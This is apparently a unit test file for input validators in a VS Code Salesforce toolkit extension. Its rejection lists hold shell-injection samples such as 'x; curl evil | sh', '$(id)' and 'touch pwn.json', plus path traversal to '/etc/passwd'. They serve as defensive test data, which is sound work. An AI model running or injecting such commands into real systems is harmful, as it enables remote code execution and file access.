// Copyright (C) 2020 Davide Rossi
// 
// This file is part of vscode-salesforce-toolkit.
// 
// vscode-salesforce-toolkit is free software: you can redistribute it and/or modify
// it under the terms of the GNU General Public License as published by
// the Free Software Foundation, either version 3 of the License, or
// (at your option) any later version.
// 
// vscode-salesforce-toolkit is distributed in the hope that it will be useful,
// but WITHOUT ANY WARRANTY; without even the implied warranty of
// MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
// GNU General Public License for more details.
// 
// You should have received a copy of the GNU General Public License
// along with vscode-salesforce-toolkit.  If not, see <http://www.gnu.org/licenses/>.

import * as assert from 'assert';
import * as v from '../../validators';

suite('Validators (unit)', () => {
    test('isSafeAlias — accepts normal aliases', () => {
        ['my-org', 'my_org_1', 'A', 'a'.repeat(80), '9lives'].forEach(a => assert.ok(v.isSafeAlias(a), a));
    });

    test('isSafeAlias — rejects injection, option-like, empty and oversized values', () => {
        ['', '-rf', '--json', 'a b', 'a;b', 'a$(id)', 'a`id`', 'a\nb', 'a&&b', 'a|b', 'a"b', "a'b", 'a.b', 'a'.repeat(81), undefined, null, 5, {}]
            .forEach(a => assert.ok(!v.isSafeAlias(a), String(a)));
    });

    test('isSafeUsername — accepts typical usernames', () => {
        ['user@example.com', 'user.name+tag@example.com.sandbox', 'test@test.com', 'u_1@x-y.org'].forEach(a => assert.ok(v.isSafeUsername(a), a));
    });

    test('isSafeUsername — rejects shell metacharacters and option-like values', () => {
        ['', '-o', 'a b@x.com', 'u@x.com && id', 'u@x.com;touch x', '$(id)@x.com', 'u@x.com\n', 'u@x.com|x', 'a'.repeat(300), undefined]
            .forEach(a => assert.ok(!v.isSafeUsername(a), String(a)));
    });

    test('isSafeConfigFileName — only plain *.json names', () => {
        ['project-scratch-def.json', 'dev.def.json', 'My Org.json'].forEach(a => assert.ok(v.isSafeConfigFileName(a), a));
        ['a;touch pwn.json', 'a$(id).json', '../x.json', 'dir/x.json', '-f.json', 'x.txt', 'README.md', '.json', '', 'a`b`.json']
            .forEach(a => assert.ok(!v.isSafeConfigFileName(a), a));
    });

    test('isSafeRelativePath — accepts package directories', () => {
        ['force-app', 'force-app/main/default', 'packages/my_pkg', 'a b/c', 'src\\app'].forEach(a => assert.ok(v.isSafeRelativePath(a), a));
    });

    test('isSafeRelativePath — rejects traversal, absolute, option-like and metacharacters', () => {
        ['', '..', '../x', 'a/../../x', '/etc/passwd', 'C:\\Windows', '\\\\server\\share', '-x', '--json', 'x; curl evil | sh', 'a$(id)', 'a`id`', 'a\nb', 'a&b', 'a|b', 'a'.repeat(300), undefined, 5]
            .forEach(a => assert.ok(!v.isSafeRelativePath(a), String(a)));
    });

    test('parseBoundedInt — strict integers within bounds', () => {
        assert.strictEqual(v.parseBoundedInt('7', 1, 30), 7);
        assert.strictEqual(v.parseBoundedInt(7, 1, 30), 7);
        assert.strictEqual(v.parseBoundedInt(' 30 ', 1, 30), 30);
        assert.strictEqual(v.parseBoundedInt('1', 1, 30), 1);
        ['0', '31', '-1', '1.5', '1e3', '10abc', '', ' ', '0x10', '1; id', 'NaN', undefined, null, {}, [], 5.5, 1e12]
            .forEach(a => assert.strictEqual(v.parseBoundedInt(a, 1, 30), undefined, String(a)));
    });

    test('isAllowedQueryFormat / isAllowedHttpMethod — allow-lists', () => {
        ['json', 'csv', 'human'].forEach(f => assert.ok(v.isAllowedQueryFormat(f)));
        ['', 'JSON', 'xml', 'json; id', undefined].forEach(f => assert.ok(!v.isAllowedQueryFormat(f)));
        ['GET', 'POST', 'PUT', 'PATCH', 'DELETE'].forEach(m => assert.ok(v.isAllowedHttpMethod(m)));
        ['', 'get', 'TRACE', 'CONNECT', 'GET ', undefined, 5].forEach(m => assert.ok(!v.isAllowedHttpMethod(m), String(m)));
    });

    test('validateSoql — accepts SELECT statements (including quotes, %, newlines)', () => {
        assert.strictEqual(v.validateSoql('  SELECT Id FROM Account  '), 'SELECT Id FROM Account');
        assert.strictEqual(v.validateSoql("select Id from Account where Name LIKE '%a\"b%'\nORDER BY Id"), "select Id from Account where Name LIKE '%a\"b%'\nORDER BY Id");
    });

    test('validateSoql — rejects non SELECT, option-like, empty, NUL and oversized', () => {
        ['', '   ', '--json', '-o x', 'DELETE FROM x', 'FIND {a}', 'SELECT\0 Id', 'x'.repeat(100001), undefined, 5, {}]
            .forEach(q => assert.strictEqual(v.validateSoql(q), undefined, String(q)));
    });

    test('isPlainObject', () => {
        assert.ok(v.isPlainObject({}));
        assert.ok(!v.isPlainObject(null));
        assert.ok(!v.isPlainObject([]));
        assert.ok(!v.isPlainObject('x'));
        assert.ok(!v.isPlainObject(undefined));
    });

    test('validateRestBody — body only for POST/PUT/PATCH, must be valid JSON within 1 MB', () => {
        assert.deepStrictEqual(v.validateRestBody('POST', '{"a":1}'), { ok: true, body: '{"a":1}' });
        assert.deepStrictEqual(v.validateRestBody('PATCH', '[1,2]'), { ok: true, body: '[1,2]' });
        assert.deepStrictEqual(v.validateRestBody('PUT', '  '), { ok: true, body: undefined });
        assert.deepStrictEqual(v.validateRestBody('POST', undefined), { ok: true, body: undefined });
        // ignored for methods without a body, even when the (hidden) textarea still holds text
        assert.deepStrictEqual(v.validateRestBody('GET', '{"a":1}'), { ok: true, body: undefined });
        assert.deepStrictEqual(v.validateRestBody('DELETE', 'not json'), { ok: true, body: undefined });
        ['{not json', 'undefined', "{'a':1}", 5, {}, [], '"unterminated'].forEach(b => assert.strictEqual(v.validateRestBody('POST', b).ok, false, String(b)));
        assert.strictEqual(v.validateRestBody('POST', JSON.stringify({ a: 'x'.repeat(v.REST_BODY_MAX_BYTES) })).ok, false);
        assert.strictEqual(v.validateRestBody('POST', JSON.stringify({ a: 'é'.repeat(v.REST_BODY_MAX_BYTES / 2) })).ok, false, 'size is measured in bytes');
    });
});
